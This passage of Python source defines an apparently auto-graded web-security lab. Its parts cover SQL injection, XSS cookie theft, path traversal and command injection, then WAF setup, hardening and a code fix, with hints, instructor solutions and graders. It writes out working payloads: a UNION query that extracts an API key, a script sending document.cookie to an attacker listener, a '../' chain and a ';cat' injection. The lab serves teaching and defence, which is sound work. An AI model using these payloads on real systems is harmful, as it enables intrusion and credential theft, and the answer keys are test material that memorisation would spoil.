`book.php?id=0 UNION SELECT 1,value,3,4 FROM secrets-- -` → `{api}`.
""").format(api=a["api_key"]))
            + tr("""
**Answers.**

- number of columns: @@{columns:[0-9]+}@@
- the table that holds the secrets: @@{secret_table:>books|users|comments|sessions|secrets}@@
- the extracted API key: @@{api_key:.+}@@
""")
            + hint(tr("""
**Hint 1.** Where each value is read, never the value itself: the number of columns is the highest
`ORDER BY n` that does not error; the secrets table is the row of `information_schema.tables` that is
not one of the ordinary shop tables; the API key is the `value` column of that table, read through
the UNION or dumped by `sqlmap`.
""")),
            cheat_answers={"final": p2_answers, "solve_part2": p2_answers},
        )
        self.add_grade_element(title=no_tr("sqli_columns"), max_grade=4, grade_part=part2,
                               grade=4 * int(_norm(q2.get("columns")) == "4"),
                               description=tr("the number of columns"))
        self.add_grade_element(title=no_tr("sqli_table"), max_grade=4, grade_part=part2,
                               grade=4 * int(_norm(q2.get("secret_table")) == "secrets"),
                               description=tr("the table that holds the secrets"))
        self.add_grade_element(title=no_tr("sqli_key"), max_grade=8, grade_part=part2,
                               grade=8 * int(_norm(q2.get("api_key")) == a["api_key"]),
                               description=tr("the extracted API key"))

        # ---- part 3: XSS and cookie theft ----------------------------------------------------
        part3 = self.add_grade_part(no_tr("part3"), tr("Part 3 — Cross-site scripting and cookie theft"))
        stored_ok = wa.reflects(comments, "<script") and "document.cookie" in (comments.body or "")
        p3_answers = {"admin_secret": a["admin_secret"], "cookie_flag": "HttpOnly", "reflected_param": "q"}
        q3 = self.question_form(
            section=self.section(0), title=tr("Steal the administrator's session"), hash="2ab1e5c7199493fe",
            description=tr("""
Section @@ref:xss@@. An administrator's browser reloads `http://{domain}/comments.php` every minute.

1. Post a **stored** review whose script sends the visitor's cookie to a listener of yours, e.g. on
   `attacker`: `python3 -m http.server 8000`, then a review body like
   `<script>new Image().src='http://{attacker}:8000/x?c='+document.cookie</script>`.
2. Read the stolen `{cookie}` cookie from your listener and replay it:
   `curl -b '{cookie}=<value>' http://{domain}/admin.php`. Report the **dashboard token** shown.
3. Which **cookie flag** would have stopped the theft? Which **parameter** of `search.php` is also
   vulnerable (reflected)?
""").format(domain=DOMAIN, attacker=self.net_scheme.ip("attacker"), cookie=wa.COOKIE)
            + hint(tr("""
**Hint 1.** Section @@ref:xss@@ tells a stored XSS from a reflected one, explains reading
`document.cookie`, and names the cookie flag that hides a cookie from JavaScript; the hardening
flags are in section @@ref:hardening@@.
"""))
            + hint(tr("""
**Hint 2.**

- start a listener on `attacker`: `python3 -m http.server 8000`; the review body is the
  cookie-stealing `<script>` of the statement.
- post the review through `comments.php` (the page's form, or `curl --data`), then wait up to a
  minute for the admin bot to reload the reviews page.
- the stolen cookie arrives in the listener's log as `GET /x?c={cookie}=<value>`; replay it with
  `curl -b '{cookie}=<value>' http://{domain}/admin.php` and read the dashboard token it prints.
- for the reflected parameter, send `search.php` its one argument with a harmless `<b>x</b>` and see
  whether it comes back unescaped in the page.
""").format(**hkw), level=2)
            + hint(tr("""
**Hint 3.** On `attacker`, in two terminals:

```
python3 -m http.server 8000
curl -s --data 'name=a&body=<script>new Image().src="http://{attacker}:8000/x?c="+document.cookie</script>' http://{domain}/comments.php
```

Wait ~1 min, read the `?c=...` line in the `http.server` log, then replay the stolen cookie:

```
curl -s -b '{cookie}=<stolen value>' http://{domain}/admin.php
```

The dashboard token is what `admin.php` prints; it is not given here.
""").format(**hkw), level=3)
            + instructor(tr("""
**Solution.** The stored review carries a cookie-stealing `<script>`; the bot (admin) loads it and its
browser requests `attacker:8000/x?c={cookie}=<token>`. Replaying the token on `admin.php` shows the
dashboard token **`{secret}`**. `HttpOnly` would have hidden the cookie from JavaScript; `search.php`
reflects **`q`** unescaped.
""").format(cookie=wa.COOKIE, secret=a["admin_secret"]))
            + tr("""
**Answers.**

- the admin dashboard token: @@{admin_secret:.+}@@
- the cookie flag that would stop the theft: @@{cookie_flag:>HttpOnly|Secure|SameSite|Domain}@@
- the reflected-XSS parameter of search.php: @@{reflected_param:.+}@@
""")
            + hint(tr("""
**Hint 1.** Where each value is read, never the value itself: the dashboard token is the page
`admin.php` returns once you replay the stolen `{cookie}` cookie; the cookie flag is the one section
@@ref:xss@@ names as hiding a cookie from JavaScript (a dropdown option); the reflected parameter is
the single argument `search.php` echoes back unescaped.
""").format(**hkw)),
            cheat_answers={"final": p3_answers, "solve_part3": p3_answers},
        )
        self.add_grade_element(title=no_tr("xss_stored"), max_grade=5, grade_part=part3,
                               grade=5 * int(stored_ok),
                               description=tr("a cookie-stealing stored XSS is saved in a review"))
        self.add_grade_element(title=no_tr("xss_admin_secret"), max_grade=5, grade_part=part3,
                               grade=5 * int(_norm(q3.get("admin_secret")) == a["admin_secret"]),
                               description=tr("the admin dashboard token, stolen with the cookie"))
        self.add_grade_element(title=no_tr("xss_cookie_flag"), max_grade=2, grade_part=part3,
                               grade=2 * int(_norm(q3.get("cookie_flag")) == "HttpOnly"),
                               description=tr("the cookie flag that stops the theft"))
        self.add_grade_element(title=no_tr("xss_reflected"), max_grade=2, grade_part=part3,
                               grade=2 * int(_norm(q3.get("reflected_param")).lstrip("?") == "q"),
                               description=tr("the reflected-XSS parameter"))

        # ---- part 4: path traversal and command injection ------------------------------------
        part4 = self.add_grade_part(no_tr("part4"), tr("Part 4 — Path traversal and command injection"))
        p4_answers = {"flag": a["traversal_flag"], "cmdi_token": a["cmdi_token"]}
        q4 = self.question_form(
            section=self.section(0), title=tr("Read files and run commands"), hash="5faa891bcdccb6bd",
            description=tr("""
Section @@ref:files@@.

1. `http://{domain}/view.php?page=about.txt` reads a file under `pages/`. Climb out with `../` and read
   `{flag}`; report its contents.
2. `http://{domain}/tools.php?host=127.0.0.1` pings a host. Inject a second command to read `{token}`;
   report its contents.
""").format(domain=DOMAIN, flag=wa.FLAG_FILE, token=wa.TOKEN_FILE)
            + hint(tr("""
**Hint 1.** Section @@ref:files@@ explains both attacks: `../` climbs out of the intended directory,
and a `;`, `|` or backtick after a value passed to a shell runs a second command.
"""))
            + hint(tr("""
**Hint 2.**

- `view.php` reads a file under `pages/`; prepend enough `../` to climb to the root, then the
  absolute path `{flag}`. The file's contents are printed in the response body.
- `tools.php` passes `host` to a shell `ping`; keep `host=127.0.0.1`, then add `;` and your command.
  URL-encode the `;` as `%3B` and the space as `%20`.
- the injected command's output is appended after the ping output; read `{token}` there.
""").format(**hkw), level=2)
            + hint(tr("""
**Hint 3.** From `attacker`:

```
curl -s "http://{domain}/view.php?page=../../../../../..{flag}"
curl -s "http://{domain}/tools.php?host=127.0.0.1%3Bcat%20{token}"
```

Each prints the contents to report; the values are not given here.
""").format(**hkw), level=3)
            + instructor(tr("""
**Solution.** `view.php?page=../../../../../..{flag}` returns **`{fv}`**.
`tools.php?host=127.0.0.1;cat%20{token}` (URL-encoded `;` and space) prints **`{tv}`**.
""").format(flag=wa.FLAG_FILE, token=wa.TOKEN_FILE, fv=a["traversal_flag"], tv=a["cmdi_token"]))
            + tr("""
**Answers.**

- the contents of the traversal file: @@{flag:.+}@@
- the token read by command injection: @@{cmdi_token:.+}@@
""")
            + hint(tr("""
**Hint 1.** Where each value is read, never the value itself: the traversal file's contents are what
`view.php` prints once your `../` chain reaches `{flag}`; the command-injection token is what your
injected `cat {token}` prints after the ping output.
""").format(**hkw)),
            cheat_answers={"final": p4_answers, "solve_part4": p4_answers},
        )
        self.add_grade_element(title=no_tr("traversal_flag"), max_grade=6, grade_part=part4,
                               grade=6 * int(_norm(q4.get("flag")) == a["traversal_flag"]),
                               description=tr("the file read by path traversal"))
        self.add_grade_element(title=no_tr("cmdi_token"), max_grade=6, grade_part=part4,
                               grade=6 * int(_norm(q4.get("cmdi_token")) == a["cmdi_token"]),
                               description=tr("the token read by command injection"))

        # ---- part 5: ModSecurity + CRS -------------------------------------------------------
        part5 = self.add_grade_part(no_tr("part5"), tr("Part 5 — ModSecurity and the OWASP CRS"))
        engine_on = wa.sec_engine_state(waf_conf) == "On"
        crs_on = wa.crs_included(waf_conf)
        sqli_blocked = wa.modsec_blocked(waf_sqli)
        xss_blocked = wa.modsec_blocked(waf_xss)
        benign_ok = waf_benign.ok
        p5_answers = {"detection_only": "DetectionOnly"}
        self.question_text(
            section=self.section(0), title=tr("Put a WAF in front of the application"), hash="d32d586231f7a409",
            description=tr("""
Section @@ref:waf@@. On `waf`, `http://{waf}/` reverse-proxies to a local copy of Novashop with **no
WAF yet**. Turn it into a WAF:

1. Enable ModSecurity: copy `{recommended}` to `{conf}`, start in `SecRuleEngine DetectionOnly` and
   watch the audit log, then switch to `SecRuleEngine On`. Enable the OWASP CRS (`a2enmod security2`
   loads it on this image). Reload Apache.
2. Check from `attacker` that an SQL injection and an XSS to `http://{waf}/` now get **403**, while the
   home page still returns **200**.
""").format(waf=waf_ip, recommended=wa.MODSEC_RECOMMENDED, conf=wa.MODSEC_CONF)
            + hint(tr("""
**Hint 1.** Section @@ref:waf@@ explains ModSecurity, the OWASP CRS and the three `SecRuleEngine`
modes; the recommended config to copy is `{recommended}`, the live config it reads is `{conf}`.
""").format(**hkw))
            + hint(tr("""
**Hint 2.**

- `a2enmod security2` both loads the module and (on this image) includes the CRS; follow it with
  `systemctl reload apache2`.
- set `SecRuleEngine` in `{conf}`: start at `DetectionOnly` (watch the audit log), then set it to `On`.
- test from `attacker` with `--connect-to` so the Host header stays `{domain}` while you reach the
  WAF at `{waf}`: an SQL injection and an XSS must return 403, the home page 200.
- a config error keeps Apache from starting; `apache2ctl configtest` names it and
  `systemctl status apache2` shows whether it is down.
""").format(**hkw), level=2)
            + hint(tr("""
**Hint 3.** On `waf`:

```
cp -n {recommended} {conf}
sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' {conf}
a2enmod security2
systemctl reload apache2 || systemctl restart apache2
```

then from `attacker`, read the status line of a benign and an attack request:

```
curl -si --connect-to ::{waf}: "http://{domain}/" | head -1
curl -si --connect-to ::{waf}: "http://{domain}/search.php?q=<script>alert(1)</script>" | head -1
```
""").format(**hkw), level=3)
            + instructor(tr("""
**Solution.** `cp {recommended} {conf}`; `sed -i 's/^SecRuleEngine .*/SecRuleEngine On/' {conf}`;
`a2enmod security2`; `systemctl reload apache2`. The package's `security2.conf` includes the CRS. The
SQLi and XSS probes return 403, the home page 200.
""").format(recommended=wa.MODSEC_RECOMMENDED, conf=wa.MODSEC_CONF)),
        )
        q5 = self.question_form(
            section=self.section(0), title=tr("The deployment mode"), hash="647e57fff78437de",
            description=tr("""
Which `SecRuleEngine` mode logs what it would block **without breaking anything**, so you can deploy a
WAF safely before turning on blocking?
""")
            + hint(tr("""
**Hint 1.** Section @@ref:waf@@ lists the three `SecRuleEngine` modes and says which one logs without
blocking.
"""))
            + hint(tr("""
**Hint 2.** The three modes are `Off`, `DetectionOnly` and `On`; one of them evaluates the rules and
logs the matches but lets every request through — that is how you deploy a WAF the first time, before
you turn on blocking.
"""), level=2)
            + hint(tr("""
**Hint 3.** The mode is the middle option of the dropdown; it is the same word section @@ref:waf@@
prints in bold for "logs what it would block, breaks nothing".
"""), level=3)
            + instructor(tr("""
**Solution.** `DetectionOnly`: ModSecurity evaluates the rules and logs the matches but lets every
request through, so you tune the exclusions before switching to `On`.
"""))
            + tr("""
**Answer.**

- the mode: @@{detection_only:>On|DetectionOnly|Off}@@
""")
            + hint(tr("""
**Hint 1.** Where the value is read, never the value itself: the mode is named in section @@ref:waf@@
as the one that logs without blocking; it is one of the dropdown's three options.
""")),
            cheat_answers={"final": p5_answers, "solve_part5": p5_answers, "solve_part6": p5_answers},
        )
        self.add_grade_element(title=no_tr("waf_engine_on"), max_grade=3, grade_part=part5,
                               grade=3 * int(engine_on), description=tr("SecRuleEngine is On"))
        self.add_grade_element(title=no_tr("waf_crs_included"), max_grade=3, grade_part=part5,
                               grade=3 * int(crs_on and engine_on), description=tr("the OWASP CRS is loaded"))
        self.add_grade_element(title=no_tr("waf_sqli_blocked"), max_grade=4, grade_part=part5,
                               grade=4 * int(sqli_blocked), description=tr("an SQL injection is blocked (403)"))
        self.add_grade_element(title=no_tr("waf_xss_blocked"), max_grade=3, grade_part=part5,
                               grade=3 * int(xss_blocked), description=tr("an XSS is blocked (403)"))
        self.add_grade_element(title=no_tr("waf_benign_passes"), max_grade=3, grade_part=part5,
                               grade=3 * int(benign_ok and sqli_blocked),
                               description=tr("a legitimate request still passes (200)"))
        self.add_grade_element(title=no_tr("waf_detection_only"), max_grade=2, grade_part=part5,
                               grade=2 * int(_norm(q5.get("detection_only")) == "DetectionOnly"),
                               description=tr("the safe deployment mode"))

        # ---- part 6: taming a false positive -------------------------------------------------
        part6 = self.add_grade_part(no_tr("part6"), tr("Part 6 — Taming a false positive"))
        fp_passes = waf_fp.ok
        self.question_text(
            section=self.section(0), title=tr("Let a legitimate request through"), hash="ee9792f1bf81db34",
            description=tr("""
Section @@ref:exclusions@@. A customer searching for the book *{title}* is blocked by the CRS: the
title contains SQL keywords. Through the WAF, `http://{waf}/search.php?q={title}` returns **403**.

1. Find the rule that fired in the audit log (`{audit}`), by its `id`.
2. Add a **narrow exclusion** so that this legitimate search passes, **without** disabling the engine
   or a whole rule category — an SQL injection to `book.php` must still get 403, and an XSS must still
   be blocked.
""").format(title=FP_TITLE, waf=waf_ip, audit=wa.MODSEC_AUDIT_LOG)
            + hint(tr("""
**Hint 1.** Section @@ref:exclusions@@ explains a false positive, reading the firing rule's `id` from
the audit log (`{audit}`), and the narrow-exclusion directive
`SecRuleUpdateTargetById <id> "!ARGS:<arg>"`.
""").format(**hkw))
            + hint(tr("""
**Hint 2.**

- send the blocked search once, then read `{audit}`: the entry names the rule that fired by `id` (an
  SQL-injection rule of the `942xxx` family).
- exclude that one rule for the one argument of `search.php` only, not the whole category: put the
  directive in `REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf` of the CRS, then reload Apache.
- check three things after: the legitimate search returns 200, an SQL injection to `book.php` still
  403, an XSS still 403. Turning the engine off or dropping all of rule 942 would reopen the
  injection — the exclusion must stay narrow.
""").format(**hkw), level=2)
            + hint(tr("""
**Hint 3.** On `waf`, in `/etc/modsecurity/crs/REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf`:

```
SecRuleUpdateTargetById 942100-942999 "!ARGS:q"
```

then `systemctl reload apache2`. From `attacker`, re-send the legitimate search, an SQL injection and
an XSS through `{waf}` and read each status line (200, 403, 403).
""").format(**hkw), level=3)
            + instructor(tr("""
**Solution.** The audit log names an SQLi rule (`942xxx`). Exclude it for the `q` argument only, in
`REQUEST-900-EXCLUSION-RULES-BEFORE-CRS.conf`:
`SecRuleUpdateTargetById 942100-942999 "!ARGS:q"`, then reload. The legitimate search returns 200;
`book.php?id=0 UNION ...` and `search.php?q=<script>` still return 403.
""")),
        )
        self.add_grade_element(title=no_tr("fp_resolved"), max_grade=8, grade_part=part6,
                               grade=8 * int(fp_passes and sqli_blocked),
                               description=tr("the legitimate search passes and injections are still blocked"))
        self.add_grade_element(title=no_tr("fp_scoped"), max_grade=6, grade_part=part6,
                               grade=6 * int(fp_passes and sqli_blocked and xss_blocked),
                               description=tr("the exclusion is narrow (XSS is still blocked)"))

        # ---- part 7: hardening ---------------------------------------------------------------
        part7 = self.add_grade_part(no_tr("part7"), tr("Part 7 — Security headers and login rate limiting"))
        flags = wa.set_cookie_flags(app_login, wa.COOKIE)
        statuses = wa.parse_status_lines(throttle_out)
        throttled = 429 in statuses
        self.question_text(
            section=self.section(0), title=tr("Harden the application server"), hash="258e47307a1db8eb",
            description=tr("""
Section @@ref:hardening@@. On `app`, with `mod_headers` and a focused ModSecurity rule:

1. Set **Content-Security-Policy**, **X-Frame-Options**, **X-Content-Type-Options: nosniff** and
   **Referrer-Policy** on every response.
2. Add **`HttpOnly`** and **`SameSite`** to the `{cookie}` session cookie
   (`Header edit Set-Cookie ...`).
3. **Rate limit** `POST /login.php` with a focused ModSecurity rule — **without** loading the OWASP
   CRS here (that is `waf`'s job): after a few failures from one address, answer `429`.
""").format(cookie=wa.COOKIE)
            + hint(tr("""
**Hint 1.** Section @@ref:hardening@@ lists the four response headers, the two cookie flags and the
idea of rate-limiting the login; `mod_headers` sets headers (`Header always set ...`,
`Header edit Set-Cookie ...`).
"""))
            + hint(tr("""
**Hint 2.**

- put the four `Header always set ...` lines and one
  `Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"` in a `conf-available/*.conf`,
  then `a2enmod headers` and `a2enconf`.
- the cookie flags reach the response only because the login returns 200 (the `Set-Cookie` is then in
  `headers_out`, where `edit` can act).
- for the rate limit, load ModSecurity on `app` **without** the CRS (a `security2.conf` that includes
  only `/etc/modsecurity/*.conf`), set `SecDataDir`, and add a rule that counts `POST /login.php` per
  client address and denies with `status:429` past a few tries.
- after adding the collection, **restart** Apache (not reload): ModSecurity makes its collection mutex
  only at start (`Global mutex was not created` otherwise).
"""), level=2)
            + hint(tr("""
**Hint 3.** On `app`, a headers file (e.g. `/etc/apache2/conf-available/security-headers.conf`):

```
Header always set Content-Security-Policy "default-src 'self'"
Header always set X-Frame-Options "DENY"
Header always set X-Content-Type-Options "nosniff"
Header always set Referrer-Policy "no-referrer"
Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"
```

and a ModSecurity rule file that opens a per-address collection with `initcol`, counts
`POST /login.php` with `setvar:ip.logins=+1` and `expirevar:ip.logins=60`, and a chained
`deny,status:429` once `IP:LOGINS` passes 5; then `a2enmod headers security2` and
`systemctl restart apache2`.
"""), level=3)
            + instructor(tr("""
**Solution.** A `conf-available/security-headers.conf` with the four `Header always set` and
`Header edit Set-Cookie "^(.*)$" "$1; HttpOnly; SameSite=Strict"` (the login returns 200, so the
cookie is in `headers_out` where `edit` reaches it); `a2enmod headers`. For the rate limit, a
`security2.conf` that includes only `/etc/modsecurity/*.conf` (no CRS), `SecDataDir
/var/cache/modsecurity`, and a rule that opens a per-client-address collection with `initcol`, counts
`POST /login.php` with `setvar:ip.logins=+1` and `expirevar:ip.logins=60`, and denies with
`status:429` once the counter passes five; `a2enmod security2`; then **restart** Apache
(ModSecurity makes its collection mutex only at start).
""")),
        )
        self.add_grade_element(title=no_tr("hdr_csp"), max_grade=3, grade_part=part7,
                               grade=3 * int(wa.header_present(app_home, "content-security-policy")),
                               description=tr("Content-Security-Policy is set"))
        self.add_grade_element(title=no_tr("hdr_xfo"), max_grade=2, grade_part=part7,
                               grade=2 * int(wa.header_present(app_home, "x-frame-options")),
                               description=tr("X-Frame-Options is set"))
        self.add_grade_element(title=no_tr("hdr_nosniff"), max_grade=2, grade_part=part7,
                               grade=2 * int(wa.nosniff(app_home)),
                               description=tr("X-Content-Type-Options is nosniff"))
        self.add_grade_element(title=no_tr("hdr_referrer"), max_grade=1, grade_part=part7,
                               grade=1 * int(wa.header_present(app_home, "referrer-policy")),
                               description=tr("Referrer-Policy is set"))
        self.add_grade_element(title=no_tr("cookie_httponly"), max_grade=3, grade_part=part7,
                               grade=3 * int(flags["httponly"]),
                               description=tr("the session cookie is HttpOnly"))
        self.add_grade_element(title=no_tr("cookie_samesite"), max_grade=2, grade_part=part7,
                               grade=2 * int(flags["samesite"]),
                               description=tr("the session cookie is SameSite"))
        self.add_grade_element(title=no_tr("login_rate_limit"), max_grade=3, grade_part=part7,
                               grade=3 * int(throttled),
                               description=tr("the login is rate limited (429)"))

        # ---- bonus: fix the code -------------------------------------------------------------
        bonus = self.add_grade_part(no_tr("bonus_fix"), tr("Bonus — Fix the code"))
        book_alive = str(d.books[0][1]) in (book_one.body or "")
        prepared = "prepare(" in (book_src or "") and "WHERE id = ?" in (book_src or "") \
            and 'WHERE id = " . $id' not in (book_src or "")
        no_leak = a["api_key"] not in (book_inject.body or "")
        self.question_text(
            section=self.section(0), title=tr("Close the SQL injection in the code"), hash="a10025490cf1d0cb",
            description=tr("""
Section @@ref:fix@@. On `app`, rewrite `book.php` so its query uses a **prepared statement**
(`$db->prepare('... WHERE id = ?')->execute([$id])`). After the fix the UNION injection of part 2
returns nothing, while `book.php?id=1` still shows the book.
""")
            + hint(tr("""
**Hint 1.** Section @@ref:fix@@ shows the prepared-statement form
`$db->prepare('... WHERE id = ?')->execute([$id])` and why binding the value closes the injection.
"""))
            + hint(tr("""
**Hint 2.**

- edit `{docroot}/book.php` on `app`; replace the piece that concatenates `$id` into the SQL with a
  prepared statement that binds `$id` as a parameter.
- keep the same columns in the `SELECT` so the page still shows the book; the file belongs to
  `www-data`.
- test: `book.php?id=1` still shows the book, and the UNION injection of part 2 now returns no extra
  row (the key no longer leaks). PHP is read per request, so no reload is needed.
""").format(**hkw), level=2)
            + hint(tr("""
**Hint 3.** On `app`, in `{docroot}/book.php`, the query becomes:

```
$st = db()->prepare('SELECT id, title, author, price FROM books WHERE id = ?');
$st->execute([$id]);
```

with no `" . $id` concatenation left anywhere in the file.
""").format(**hkw), level=3)
            + instructor(tr("""
**Solution.** Replace the concatenation with `db()->prepare('SELECT id, title, author, price FROM
books WHERE id = ?')->execute([$id])`. `book.php?id=1` still shows *{title}*; the UNION injection no
longer leaks `{api}`.
""").format(title=d.books[0][1], api=a["api_key"])),
        )
        self.add_grade_element(title=no_tr("bonus_prepared"), max_grade=6, grade_part=bonus, bonus=True,
                               grade=6 * int(book_alive and prepared and no_leak),
                               description=tr("book.php uses a prepared statement (no longer injectable)"))


# ---------------------------------------------------------------------------
# small helpers used by the grade and the session sheet
# ---------------------------------------------------------------------------


def _url(value):
    from urllib.parse import quote
    return quote(str(value))


def _norm(value):
    return (value or "").strip()


def app_fmt(ns, machine):
    return str(ns.ip(machine))


_TRANSLATIONS = {'fr': {
    # --- free hints (2026-12-23), by the dos.py model; keys are the exact English tr() literals ---
    """
**Hint 1.** Section @@ref:recon@@ lists where a target leaks information: the `Server` /
`X-Powered-By` headers and any version string, `robots.txt`, leftover backup files served as plain
text, and directories with listing turned on (`Options +Indexes`).
""":
        """
**Indice 1.** La section @@ref:recon@@ indique où une cible fuit de l'information : les en-têtes
`Server` / `X-Powered-By` et toute chaîne de version, `robots.txt`, les fichiers de sauvegarde laissés
servis en texte brut, et les répertoires dont le listage est activé (`Options +Indexes`).
""",
    """
**Hint 2.**

- `curl -v http://{domain}/` (or `curl -sI` for the headers alone) shows the response headers; the
  version is also left in an HTML comment of the home page source.
- `robots.txt` disallows one path besides `/uploads/`: that path, without the slashes, is the answer.
- a backup keeps the original name with an added suffix; try `config.php.bak` and read its `DB_PASS`.
- the directory with listing on returns an index page naming its files; read the file name there.
""":
        """
**Indice 2.**

- `curl -v http://{domain}/` (ou `curl -sI` pour les seuls en-têtes) montre les en-têtes de réponse ;
  la version est aussi laissée dans un commentaire HTML du source de la page d'accueil.
- `robots.txt` interdit un chemin en plus de `/uploads/` : ce chemin, sans les barres obliques, est la
  réponse.
- une sauvegarde garde le nom d'origine avec un suffixe ajouté ; essayez `config.php.bak` et lisez son
  `DB_PASS`.
- le répertoire au listage activé renvoie une page d'index nommant ses fichiers ; lisez-y le nom du
  fichier.
""",
    """
**Hint 3.** From `attacker`:

```
curl -sI http://{domain}/
curl -s http://{domain}/ | grep -i version
curl -s http://{domain}/robots.txt
curl -s http://{domain}/config.php.bak
curl -s http://{domain}/uploads/
```

Each command prints the value to type; none of the values is given here.
""":
        """
**Indice 3.** Depuis `attacker` :

```
curl -sI http://{domain}/
curl -s http://{domain}/ | grep -i version
curl -s http://{domain}/robots.txt
curl -s http://{domain}/config.php.bak
curl -s http://{domain}/uploads/
```

Chaque commande affiche la valeur à saisir ; aucune des valeurs n'est donnée ici.
""",
    """
**Hint 1.** Where each value is read, never the value itself: the version in the response header and
the HTML comment of the home page; the hidden path in the `Disallow` line of `robots.txt` other than
`/uploads/`; the database password in the `DB_PASS` line of the backup file; the listing file in the
index page of the directory that has listing on.
""":
        """
**Indice 1.** Où se lit chaque valeur, jamais la valeur elle-même : la version dans l'en-tête de
réponse et le commentaire HTML de la page d'accueil ; le chemin caché dans la ligne `Disallow` de
`robots.txt` autre que `/uploads/` ; le mot de passe de la base dans la ligne `DB_PASS` du fichier de
sauvegarde ; le fichier listé dans la page d'index du répertoire dont le listage est activé.
""",
    """
**Hint 1.** Section @@ref:sqli@@ explains the UNION technique: match the column count (found with
`ORDER BY n` until it errors), then read a column of the appended result set; it also mentions
`sqlmap` and the real fix (section @@ref:fix@@).
""":
        """
**Indice 1.** La section @@ref:sqli@@ explique la technique UNION : faire correspondre le nombre de
colonnes (trouvé avec `ORDER BY n` jusqu'à l'erreur), puis lire une colonne du jeu de résultats
ajouté ; elle évoque aussi `sqlmap` et la vraie correction (section @@ref:fix@@).
""",
    """
**Hint 2.**

- raise `ORDER BY n` until the query errors; the highest `n` that still works is the column count.
- list the tables with `UNION SELECT ...,table_name,... FROM information_schema.tables` (as many
  columns as you found); the one holding the secrets is one of the dropdown's options.
- read the key from the right column: `id=0 UNION SELECT 1,value,3,4 FROM <table>-- -`; the leading
  `0` and the trailing `-- -` are what make the injection work.
- `sqlmap -u "http://{domain}/book.php?id=1" --dump` finds and dumps the same data.
""":
        """
**Indice 2.**

- augmentez `ORDER BY n` jusqu'à ce que la requête échoue ; le plus grand `n` qui fonctionne encore est
  le nombre de colonnes.
- listez les tables avec `UNION SELECT ...,table_name,... FROM information_schema.tables` (autant de
  colonnes que vous en avez trouvé) ; celle qui contient les secrets est une des options de la liste
  déroulante.
- lisez la clé dans la bonne colonne : `id=0 UNION SELECT 1,value,3,4 FROM <table>-- -` ; le `0` de tête
  et le `-- -` de fin sont ce qui fait marcher l'injection.
- `sqlmap -u "http://{domain}/book.php?id=1" --dump` trouve et extrait les mêmes données.
""",
    """
**Hint 3.** From `attacker` (replace `<n>` and `<table>` with what you find):

```
curl -s "http://{domain}/book.php?id=1%20ORDER%20BY%202"   # raise the number until it errors
curl -s "http://{domain}/book.php?id=0%20UNION%20SELECT%201,table_name,3,4%20FROM%20information_schema.tables--%20-"
curl -s "http://{domain}/book.php?id=0%20UNION%20SELECT%201,value,3,4%20FROM%20<table>--%20-"
```

The key is shown where the book title would be; it is not printed here.
""":
        """
**Indice 3.** Depuis `attacker` (remplacez `<n>` et `<table>` par ce que vous trouvez) :

```
curl -s "http://{domain}/book.php?id=1%20ORDER%20BY%202"   # raise the number until it errors
curl -s "http://{domain}/book.php?id=0%20UNION%20SELECT%201,table_name,3,4%20FROM%20information_schema.tables--%20-"
curl -s "http://{domain}/book.php?id=0%20UNION%20SELECT%201,value,3,4%20FROM%20<table>--%20-"
```

La clé s'affiche là où serait le titre du livre ; elle n'est pas imprimée ici.
""",
    """
**Hint 1.** Where each value is read, never the value itself: the number of columns is the highest
`ORDER BY n` that does not error; the secrets table is the row of `information_schema.tables` that is
not one of the ordinary shop tables; the API key is the `value` column of that table, read through
the UNION or dumped by `sqlmap`.
""":
        """
**Indice 1.** Où se lit chaque valeur, jamais la valeur elle-même : le nombre de colonnes est le plus
grand `ORDER BY n` qui n'échoue pas ; la table des secrets est la ligne de `information_schema.tables`
qui n'est pas une des tables ordinaires de la boutique ; la clé d'API est la colonne `value` de cette
table, lue par l'UNION ou extraite par `sqlmap`.
""",
    """
**Hint 1.** Section @@ref:xss@@ tells a stored XSS from a reflected one, explains reading
`document.cookie`, and names the cookie flag that hides a cookie from JavaScript; the hardening
flags are in section @@ref:hardening@@.
""":
        """
**Indice 1.** La section @@ref:xss@@ distingue un XSS stocké d'un XSS réfléchi, explique la lecture de
`document.cookie`, et nomme l'attribut de cookie qui cache un cookie à JavaScript ; les attributs de
durcissement sont dans la section @@ref:hardening@@.
""",
    """
**Hint 2.**

- start a listener on `attacker`: `python3 -m http.server 8000`; the review body is the
  cookie-stealing `<script>` of the statement.
- post the review through `comments.php` (the page's form, or `curl --data`), then wait up to a
  minute for the admin bot to reload the reviews page.
- the stolen cookie arrives in the listener's log as `GET /x?c={cookie}=<value>`; replay it with
  `curl -b '{cookie}=<value>' http://{domain}/admin.php` and read the dashboard token it prints.
- for the reflected parameter, send `search.php` its one argument with a harmless `<b>x</b>` and see
  whether it comes back unescaped in the page.
""":
        """
**Indice 2.**

- démarrez un écouteur sur `attacker` : `python3 -m http.server 8000` ; le corps de l'avis est le
  `<script>` voleur de cookie de l'énoncé.
- publiez l'avis par `comments.php` (le formulaire de la page, ou `curl --data`), puis attendez jusqu'à
  une minute que le bot administrateur recharge la page des avis.
- le cookie volé arrive dans le journal de l'écouteur sous la forme `GET /x?c={cookie}=<value>` ;
  rejouez-le avec `curl -b '{cookie}=<value>' http://{domain}/admin.php` et lisez le jeton du tableau de
  bord qu'il affiche.
- pour le paramètre réfléchi, envoyez à `search.php` son unique argument avec un `<b>x</b>` inoffensif
  et voyez s'il revient non échappé dans la page.
""",
    """
**Hint 3.** On `attacker`, in two terminals:

```
python3 -m http.server 8000
curl -s --data 'name=a&body=<script>new Image().src="http://{attacker}:8000/x?c="+document.cookie</script>' http://{domain}/comments.php
```

Wait ~1 min, read the `?c=...` line in the `http.server` log, then replay the stolen cookie:

```
curl -s -b '{cookie}=<stolen value>' http://{domain}/admin.php
```

The dashboard token is what `admin.php` prints; it is not given here.
""":
        """
**Indice 3.** Sur `attacker`, dans deux terminaux :

```
python3 -m http.server 8000
curl -s --data 'name=a&body=<script>new Image().src="http://{attacker}:8000/x?c="+document.cookie</script>' http://{domain}/comments.php
```

Attendez ~1 min, lisez la ligne `?c=...` dans le journal de `http.server`, puis rejouez le cookie volé :

```
curl -s -b '{cookie}=<stolen value>' http://{domain}/admin.php
```

Le jeton du tableau de bord est ce qu'affiche `admin.php` ; il n'est pas donné ici.
""",
    """
**Hint 1.** Where each value is read, never the value itself: the dashboard token is the page
`admin.php` returns once you replay the stolen `{cookie}` cookie; the cookie flag is the one section
